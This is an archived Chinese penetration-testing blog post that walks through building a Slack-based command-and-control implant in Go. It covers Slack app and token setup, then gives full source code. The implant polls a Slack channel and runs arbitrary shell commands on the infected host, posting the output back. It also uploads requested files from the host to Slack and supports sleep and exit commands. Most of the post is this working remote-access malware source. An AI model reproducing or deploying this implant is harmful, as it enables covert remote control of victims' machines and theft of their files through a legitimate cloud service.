---
title: Slack Golang C2 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/slack-golang-c2
published_at: '2020-10-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- go
- c2
- Slack
summary: 最近在学golang，恰好看到demon分析的golang slack c2，便想着自己也来写一写。
license: 版权归原作者所有
content_hash: sha256:1a171602e217e864afa14ab8d8d43afb2118a7048cd16e5939e03e3767dc3745
---

> **原文标题**：Slack Golang C2 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/slack-golang-c2>
> **发布日期**：2020-10-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Slack Golang C2

最近在学golang，恰好看到demon分析的golang slack c2，便想着自己也来写一写。

Y4er2020年10月3日3 分钟阅读

[#go](/tags/go/)[#c2](/tags/c2/)[#Slack](/tags/Slack/)

文章目录

[配置slack](#配置slack)[golang编写](#golang编写)

最近在学golang，恰好看到demon分析的golang slack c2，便想着自己也来写一写。

## 配置slack

注册账号什么的就不说了。访问 <https://api.slack.com/> 点击 `Start Building`

![image.png](./images/01.webp)

创建一个app

![image.png](./images/02.webp)

左侧`OAuth & Permissions` -> `Scopes` 配置token权限，暂时先配置两个，之后用哪个再加。

![image.png](./images/03.webp)

然后往上翻点`Install App to Workspace`

![image.png](./images/04.webp)

点allow，然后会自动跳转到token界面，记住这个token。

![image.png](./images/05.webp)

```
[REDACTED_SLACK_TOKEN]
```

创建一个channel

![image.png](./images/06.webp)

记住你的channel链接`https://app.slack.com/client/T01C58MD8L9/C01BS6GEUJH`中的`C01BS6GEUJH`

![image.png](./images/07.webp)

通过 `/invite @myslackbot`把bot加到频道里。

然后在`https://api.slack.com/methods`是操作bot的所有api，先用`https://api.slack.com/methods/conversations.history/test`测试下获取聊天记录

配置好token和channel ID

![image.png](./images/08.webp)

点test之后获取到聊天记录

![image.png](./images/09.webp)

![image.png](./images/10.webp)

简单的流程知道了，接下来通过golang来操作api，以及编写我们的C2。

## golang编写

```go
package main

import (
	"bytes"
	"fmt"
	"github.com/tidwall/gjson"
	"io"
	"io/ioutil"
	"log"
	"mime/multipart"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

const (
	HistoryApi  = "https://slack.com/api/conversations.history"
	PostMessage = "https://slack.com/api/chat.postMessage"
	FileUpload  = "https://slack.com/api/files.upload"
	Token       = "[REDACTED_SLACK_TOKEN]"
	Channel     = "C01BS6GEUJH"
)

var Timer = 10

func sleep() {
	fmt.Sprintf("sleep %s",Timer)
	time.Sleep(time.Duration(Timer) * time.Second)
}
func main() {
	for true {
		result := ApiGet(HistoryApi, "messages.0.text")
		if strings.HasPrefix(result.Str, "shell") {
			cmdRes := ExecCommand(strings.Split(result.Str, " ")[1:])
			ApiPost(cmdRes, PostMessage)
		} else if strings.HasPrefix(result.Str, "exit") {
			os.Exit(0)
		} else if strings.HasPrefix(result.Str, "sleep") {
			s := strings.Split(result.Str, " ")[1]
			atoi, err := strconv.Atoi(s)
			if err != nil {
				ApiPost(err.Error(), PostMessage)
			}
			Timer = atoi
		} else if strings.HasPrefix(result.Str, "download") {
			filename := strings.Split(result.Str, " ")[1]
			ApiUpload(filename)
		}	else {
			fmt.Println("no command")
		}
		sleep()
	}
}

func ExecCommand(command []string) (out string) {
	fmt.Println(command)
	cmd := exec.Command(command[0], command[1:]...)
	o, err := cmd.CombinedOutput()

	if err != nil {
		out = fmt.Sprintf("shell run error: \n%s\n", err)
	} else {
		out = fmt.Sprintf("combined out:\n%s\n", string(o))
	}
	return
}

func ApiGet(apiUrl string, rule string) gjson.Result {
	r, err := http.NewRequest("GET", apiUrl, nil)
	query := r.URL.Query()
	query.Add("token", Token)
	query.Add("channel", Channel)
	query.Add("pretty", "1")
	query.Add("limit", "1")
	r.URL.RawQuery = query.Encode()
	response, err := http.DefaultClient.Do(r)
	defer response.Body.Close()
	if err != nil {
		return gjson.Result{}
	}
	bytes, _ := ioutil.ReadAll(response.Body)
	//fmt.Println(string(bytes))
	return gjson.GetBytes(bytes, rule)
}
func ApiPost(text string, apiUrl string) {
	var r http.Request
	r.ParseForm()
	r.Form.Add("token", Token)
	r.Form.Add("channel", Channel)
	r.Form.Add("pretty", "1")
	r.Form.Add("text", text)
	r.Form.Add("mrkdwn", "false")
	body := strings.NewReader(r.Form.Encode())
	response, err := http.Post(apiUrl, "application/x-www-form-urlencoded", body)
	if err != nil {
		return
	}
	bytes, _ := ioutil.ReadAll(response.Body)
	ok := gjson.GetBytes(bytes, "ok")
	fmt.Println(ok)
}
func ApiUpload(filename string) {
	//fmt.Println(filename)
	// 创建表单文件
	// CreateFormFile 用来创建表单，第一个参数是字段名，第二个参数是文件名
	buf := new(bytes.Buffer)
	writer := multipart.NewWriter(buf)
	writer.WriteField("token", Token)
	writer.WriteField("pretty", "1")
	writer.WriteField("channels", Channel)
	//writer.WriteField("filetype", "text")
	formFile, err := writer.CreateFormFile("file", filepath.Base(filename))
	if err != nil {
		log.Fatalf("Create form file failed: %s\n", err)
	}

	// 从文件读取数据，写入表单
	srcFile, err := os.Open(filename)
	if err != nil {
		log.Fatalf("%Open source file failed: s\n", err)
	}
	defer srcFile.Close()
	_, err = io.Copy(formFile, srcFile)
	if err != nil {
		log.Fatalf("Write to form file falied: %s\n", err)
	}

	// 发送表单
	contentType := writer.FormDataContentType()
	writer.Close() // 发送之前必须调用Close()以写入结尾行
	_, err = http.Post(FileUpload, contentType, buf)
	if err != nil {
		log.Fatalf("Post failed: %s\n", err)
	}
	//all, err := ioutil.ReadAll(resp.Body)
	//fmt.Println(string(all))
}
```

看下效果

{{< bilibili BV1uk4y1C7oP >}}

自己偷偷摸摸实现了很多功能，就不放了，通过slack的API可以做很多事情。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Windows本地认证NTLM Hash&LM Hash**](/posts/ntlm-hash-and-lm-hash/)

[下一篇 →**Java Agent实现反序列化注入内存shell**](/posts/javaagent-tomcat-memshell/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)
